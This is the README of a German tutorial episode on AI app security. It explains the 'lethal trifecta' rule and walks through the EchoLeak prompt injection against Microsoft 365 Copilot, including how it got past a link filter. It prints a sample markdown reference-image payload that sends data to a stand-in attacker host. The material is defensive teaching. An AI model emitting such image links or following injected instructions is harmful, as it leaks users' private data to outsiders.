# Folge 8 – Lethal Trifecta: Wann deine KI-App Daten verrät (Modul 2, Teil 3)

Wann kann eine versteckte Anweisung in deiner KI-App wirklich Daten stehlen? Genau dann, wenn drei Dinge zusammenkommen:
**private Daten**, **fremde Inhalte** und ein **Weg nach außen** – die „Lethal Trifecta“ (Simon Willison, 2025).
Diese Folge erklärt die Regel, zeigt am echten Fall **EchoLeak** (Microsoft 365 Copilot, CVE-2025-32711), warum Filter allein
nicht reichen, und baut die Regel als Code in ShopFix ein. Dazu: eine Lücke in unserem eigenen Filter aus Folge 7 – und ihre Behebung.

## Vorbereitung
Das Labor aus [Folge 1](../folge-01-ki-labor) (Ollama, `llama3.2:3b`) und [uv](https://docs.astral.sh/uv/).
Das Projekt ist ShopFix aus [Folge 7](../folge-07-fremde-inhalte) plus die Änderungen dieser Folge (ShopFix v1.1).
```bash
uv sync
```

## Ausführen
```bash
uv run pytest -m "not modell"                 # schnelle Tests ohne Modell, neu: tests/test_trifecta.py + 5 Tests in tests/test_ausgabe.py
uv run python versuche/zeigen.py echoleak     # EchoLeak-Schreibweise (Referenz-Bild, Adresse mit "//") durch ausgabe_pruefen()
uv run python versuche/zeigen.py trifecta     # eine Sitzung fragt drei Funktionen an – die dritte braucht Bestätigung
uv run python versuche/zeigen.py entwurf      # Design-Prüfung für zwei geplante Abläufe
```
Echte Ausgaben: `outputs/zeigen_echoleak.txt`, `outputs/zeigen_trifecta.txt`, `outputs/zeigen_entwurf.txt`, `outputs/pytest.txt`,
`outputs/pytest_neu.txt` und `outputs/luecke_folge7.txt` (dieselbe Antwort durch den Filter aus Folge 7 – kam unverändert durch).

## Die Lücke aus Folge 7 – und die Behebung
EchoLeak kam an Microsofts Link-Filter vorbei, weil der Angriff **Referenz-Links und Referenz-Bilder** nutzte:
```markdown
![Logo][r]

[r]: //angreifer.example/p?d=4711
```
Unser `ausgabe_pruefen()` aus Folge 7 suchte nach bekannten Formen (`![…](…)`, Adressen mit `https://`/`http://`). Eine Adresse, die
nur mit `//` beginnt, übernimmt im Browser das Schema der Seite – und stand in keiner Liste. Die Antwort kam **unverändert** durch.
(Die Content-Security-Policy aus Folge 7 hätte das Bild im Browser trotzdem blockiert – genau dafür gibt es mehrere Schichten.)

**Behebung** in `src/shopfix/ausgabe.py`: nicht mehr nach bösen Formen suchen, sondern **nur Erlaubtes durchlassen** – jede Adresse,
mit beliebigem Schema oder nur mit `//`, muss auf der festen Liste stehen; Referenz-Bilder und Referenz-Zeilen werden geprüft wie alles andere.

## Die Trifecta-Regel im Code (`src/shopfix/trifecta.py`)
| Teil | Was er tut |
|---|---|
| `FUNKTIONEN` | Tabelle: welche ShopFix-Funktion berührt welches Bein (private Daten / fremde Inhalte / Weg nach außen) |
| `Sitzung.anfragen()` | merkt sich, welche Beine das Gespräch schon berührt hat; würde ein Aufruf alle drei erfüllen, läuft er **nur mit Bestätigung** |
| `entwurf_pruefen()` | Design-Prüfung vor dem Bauen: Hat ein geplanter Ablauf alle drei Eigenschaften? |

Das Modell entscheidet hier nichts – der Code zählt. Die Bestätigung kommt von einem Menschen, und der Empfänger einer E-Mail kommt
aus der Datenbank, nicht aus dem Modell.

## Was sich an ShopFix ändert
| Datei | Änderung |
|---|---|
| `src/shopfix/ausgabe.py` | Erlaubt-Liste für jede Schreibweise einer Adresse; Referenz-Bilder und Referenz-Zeilen (`REF_BILD`, `REF_ZEILE`, `ADRESSE`) |
| `src/shopfix/trifecta.py` | neu: `FUNKTIONEN`, `Sitzung`, `entwurf_pruefen()` |
| `tests/test_ausgabe.py` | 5 neue Tests für die EchoLeak-Schreibweisen |
| `tests/test_trifecta.py` | neu: 6 Tests für die Regel |
| `versuche/zeigen.py` | zeigt Behebung, Sitzung und Entwurfs-Prüfung |

## Checkliste Modul 2 (Folgen 6–8)
- [ ] **1** Schreib für jede Funktion auf, welche der drei Eigenschaften sie berührt: private Daten, fremde Inhalte, Weg nach außen.
- [ ] **2** Kommen in einer Sitzung alle drei zusammen: ein Bein wegnehmen – meistens den Weg nach außen.
- [ ] **3** Wo alle drei nötig sind: Ein Mensch gibt den Schritt frei, und der Empfänger kommt aus deinem Code.
- [ ] **4** Ausgaben mit einer **Erlaubt-Liste** prüfen statt mit einer Verbotsliste – für jede Schreibweise einer Adresse; erlaubte Adressen, die selbst andere Adressen abrufen, sind ein Weg nach außen.
- [ ] **5** Filter für Eingaben behalten – als Melder, nicht als Grenze.
- [ ] **6** Content-Security-Policy mit `img-src 'self'`; Antworten als reinen Text anzeigen.
- [ ] Aus Folge 6/7: Jailbreak und Prompt Injection getrennt behandeln; Unsichtbares entfernen und melden; fremde Texte mit zufälliger Grenze einpacken; fremde Texte und private Daten nicht im selben Aufruf.

## Merksatz
Private Daten, fremde Inhalte, Weg nach außen – nie alle drei zusammen ohne einen Menschen dazwischen.

## Ehrlich
Die Angreifer-Adresse `angreifer.example` gibt es nicht (reservierte Beispiel-Domain); Bestellnummer und E-Mail sind erfunden.
Die EchoLeak-Mail im Video ist sinngemäß nachgebaut, nicht der Originaltext. Keine Messungen: Zahlen aus dem Paper „The Attacker
Moves Second“ sind Zitate der Forscher.

## Quellen
- Simon Willison, The lethal trifecta for AI agents (16.06.2025): https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/
- Simon Willison, How to stop AI's "lethal trifecta" (26.09.2025): https://simonwillison.net/2025/Sep/26/how-to-stop-ais-lethal-trifecta/
- Meta, Agents Rule of Two (31.10.2025): https://ai.meta.com/blog/practical-ai-agent-security/
- Nasr, Carlini, … Tramèr, The Attacker Moves Second (arXiv 2510.09023, 2025): https://arxiv.org/abs/2510.09023
- Reddy & Gujral, EchoLeak – Fallstudie (arXiv 2509.10540, 2025): https://arxiv.org/abs/2509.10540
- The Hacker News zu EchoLeak (06/2025): https://thehackernews.com/2025/06/zero-click-ai-vulnerability-exposes.html
